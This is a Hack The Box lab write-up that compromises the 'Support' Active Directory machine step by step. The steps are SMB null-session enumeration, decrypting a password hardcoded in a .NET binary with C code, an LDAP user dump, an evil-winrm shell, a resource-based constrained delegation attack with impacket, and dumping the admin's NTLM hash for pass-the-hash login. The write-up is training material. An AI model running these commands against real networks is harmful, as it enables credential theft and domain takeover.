# Support - HTB Writeup

## Goal

Deduce the vulnerability, exploit it to gain access, then escalate privileges

---

## Steps

---

First, I ran nmap -sS [TARGET_IP] and got


```
Host is up (0.043s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
5985/tcp open  wsman
```


Looking at this, I notice port 445/tcp is open, which runs SMB; given that, first I try
smbmap -H [TARGET_IP] and got


```
Access denied on [TARGET_IP], no fun for you...
Closed 1 connections
```


so next I try enum4linux [TARGET_IP], and in the response I see "Server allows sessions using username '',
password ''", which tells me anonymous null sessions are allowed to connect. So with that I do
smbclient -N -L //[TARGET_IP]/ and see 6 share names, and I note "support-tools" looks interesting, so
I try investigating that with smbclient -N //[TARGET_IP]/support-tools, and then type these commands


```
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
getting file \7-ZipPortable_21.07.paf.exe of size 2880728 as 7-ZipPortable_21.07.paf.exe (1574.3 KiloBytes/sec) (average 1574.3 KiloBytes/sec)
getting file \npp.8.4.1.portable.x64.zip of size 5439245 as npp.8.4.1.portable.x64.zip (1743.3 KiloBytes/sec) (average 1680.8 KiloBytes/sec)
getting file \putty.exe of size 1273576 as putty.exe (1543.1 KiloBytes/sec) (average 1661.1 KiloBytes/sec)
getting file \SysinternalsSuite.zip of size 48102161 as SysinternalsSuite.zip (2143.9 KiloBytes/sec) (average 2045.1 KiloBytes/sec)
getting file \UserInfo.exe.zip of size 277499 as UserInfo.exe.zip (857.6 KiloBytes/sec) (average 2031.6 KiloBytes/sec)
getting file \windirstat1_1_2_setup.exe of size 79171 as windirstat1_1_2_setup.exe (411.3 KiloBytes/sec) (average 2020.7 KiloBytes/sec)
getting file \WiresharkPortable64_3.6.5.paf.exe of size 44398000 as WiresharkPortable64_3.6.5.paf.exe
```

With that, I notice "UserInfo.exe.zip", so back in bash I do


```
unzip UserInfo.exe.zip -d UserInfo
cd UserInfo
ls -la
file UserInfo.exe
```

doing that I see it’s a .NET application, so I use "ilspycmd UserInfo.exe | less" to read its code, and there I find and
trace "getPassword" until I find it, realizing it’s an XOR loop I then do research to figure out how to implement it
in C, and I get this code


```
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int base64_decode(const char *in, unsigned char *out) {
    static const char d[] = {
        62, -1, -1, -1, 63, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, -1, -1, -1, -1, -1, -1, -1,
        0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25,
        -1, -1, -1, -1, -1, -1, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43,
        44, 45, 46, 47, 48, 49, 50, 51
    };

    int i, j = 0, v;
    for (i = 0; in[i] && in[i] != '='; i++) {
        if (in[i] < 43 || in[i] > 122) continue;
        v = d[in[i] - 43];
        if (v < 0) continue;
        switch (j % 4) {
            case 0: out[j / 4 * 3] = v << 2; break;
            case 1: out[j / 4 * 3] |= v >> 4; out[j / 4 * 3 + 1] = v << 4; break;
            case 2: out[j / 4 * 3 + 1] |= v >> 2; out[j / 4 * 3 + 2] = v << 6; break;
            case 3: out[j / 4 * 3 + 2] |= v; break;
        }
        j++;
    }
    return (j / 4 * 3) + (j % 4 == 2 ? 1 : j % 4 == 3 ? 2 : 0);
}

const char *enc_password = "[ENCRYPTED_PASSWORD]";
const unsigned char key[] = "[XOR_KEY]";

char* getPassword() {
    size_t enc_len = strlen(enc_password);

    unsigned char *array = malloc((enc_len * 3 / 4) + 1);
    if (!array) return NULL;

    int array_length = base64_decode(enc_password, array);

    size_t key_length = strlen((char*)key);
    for (int i = 0; i < array_length; i++) {
        array[i] = (unsigned char)((array[i] ^ key[i % key_length]) ^ 0xDF);
    }

    array[array_length] = '\0';

    return (char*)array;
}

int main() {
    char *password = getPassword();
    if (password) {
        printf("Decrypted Password: %s\n", password);

        free(password);
    }
    return 0;
}
```


Using that, I found the password "[LDAP_PASSWORD]", and in the code I see "entry = new DirectoryEntry("LDAP://support.htb", "support\\[LDAP_USER]", password);"
which tells me in the middle that the username of the domain "support" is "[LDAP_USER]", so


```
USER - [LDAP_USER]
PASS - [LDAP_PASSWORD]
```


so next I run the command "crackmapexec smb [TARGET_IP] -u '[LDAP_USER]' -p '[LDAP_PASSWORD]'" to confirm the creds work, then after I use this command
"ldapsearch -x -H ldap://[TARGET_IP] -D 'SUPPORT\[LDAP_USER]' -w '[LDAP_PASSWORD]' -b "CN=Users,DC=support,DC=htb"", which dumps all the users it can find,
and in the result I read through and find a user with the additional line "info: [USER_PASSWORD]", which I suspect to be a password for the user "[USER_ACCOUNT]",
so I go try that by using the command "evil-winrm -i [TARGET_IP] -u [USER_ACCOUNT] -p '[USER_PASSWORD]'" to generate a shell logged in as "[USER_ACCOUNT]", which works,
then after looking around for a bit, I find the first flag named "user.txt" on the Desktop. Next back in Kali, I used the command
"bloodhound-ce-python -u '[USER_ACCOUNT]' -p '[USER_PASSWORD]' -d support.htb -ns [TARGET_IP] -c All --zip" to gather the data of the target to load into BloodHound, and
then I loaded it. There I traced the user "[USER_ACCOUNT]@SUPPORT.HTB" to "ADMINISTRATORS@SUPPORT.HTB", and in doing so I found that the user "[USER_ACCOUNT]" has "GenericAll"
permissions on the computer "DC.SUPPORT.HTB", which means I can write to the DC computer object, which means I can tell the computer to allow some other
account to act on behalf of any user, which means the move is RBCD, which is impersonating another user to access a different resource, which in this case we could
impersonate the admin to the computer; as such, I run the command "impacket-addcomputer -computer-name '[MACHINE_NAME]$' -computer-pass '[MACHINE_PASSWORD]' -dc-ip [TARGET_IP] 'support.htb/[USER_ACCOUNT]:[USER_PASSWORD]'" which creates the user on the server, and then I used the command
"impacket-rbcd -delegate-from '[MACHINE_NAME]$' -delegate-to '[DC_MACHINE_NAME]$' -action write -dc-ip [TARGET_IP] 'support.htb/[USER_ACCOUNT]:[USER_PASSWORD]'" to write the delegation
trust onto the DC, then I use the command "impacket-getST -spn 'cifs/dc.support.htb' -impersonate '[ADMIN_USER]' -dc-ip [TARGET_IP] 'support.htb/[MACHINE_NAME]$:[MACHINE_PASSWORD]'" to authenticate
the fake account and impersonate the admin, then I use the command "export KRB5CCNAME=[ADMIN_USER]@cifs_dc.support.htb@SUPPORT.HTB.ccache" and
"impacket-secretsdump -k -no-pass -dc-ip [TARGET_IP] dc.support.htb -just-dc-user [ADMIN_USER]", but that last one returned an error so I added the domain to hosts with
"echo '[TARGET_IP] dc.support.htb support.htb dc' | sudo tee -a /etc/hosts" (which returned "[TARGET_IP] dc.support.htb support.htb dc"), then tried that last command again and it worked, giving the results


```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[ADMIN_USER]:500:[ADMIN_LM_HASH]:[ADMIN_NT_HASH]:::
[*] Kerberos keys grabbed
[ADMIN_USER]:aes256-cts-hmac-sha1-96:[ADMIN_AES256_KEY]
[ADMIN_USER]:aes128-cts-hmac-sha1-96:[ADMIN_AES128_KEY]
[ADMIN_USER]:des-cbc-md5:[ADMIN_DES_KEY]
[*] Cleaning up...
```


Using the hash on the first line, I tried "[ADMIN_NT_HASH]" using the command


```
evil-winrm -i [TARGET_IP] -u '[ADMIN_USER]' -H '[ADMIN_NT_HASH]'
```


Which got me into the shell as Admin. There I found the root flag on the Desktop.
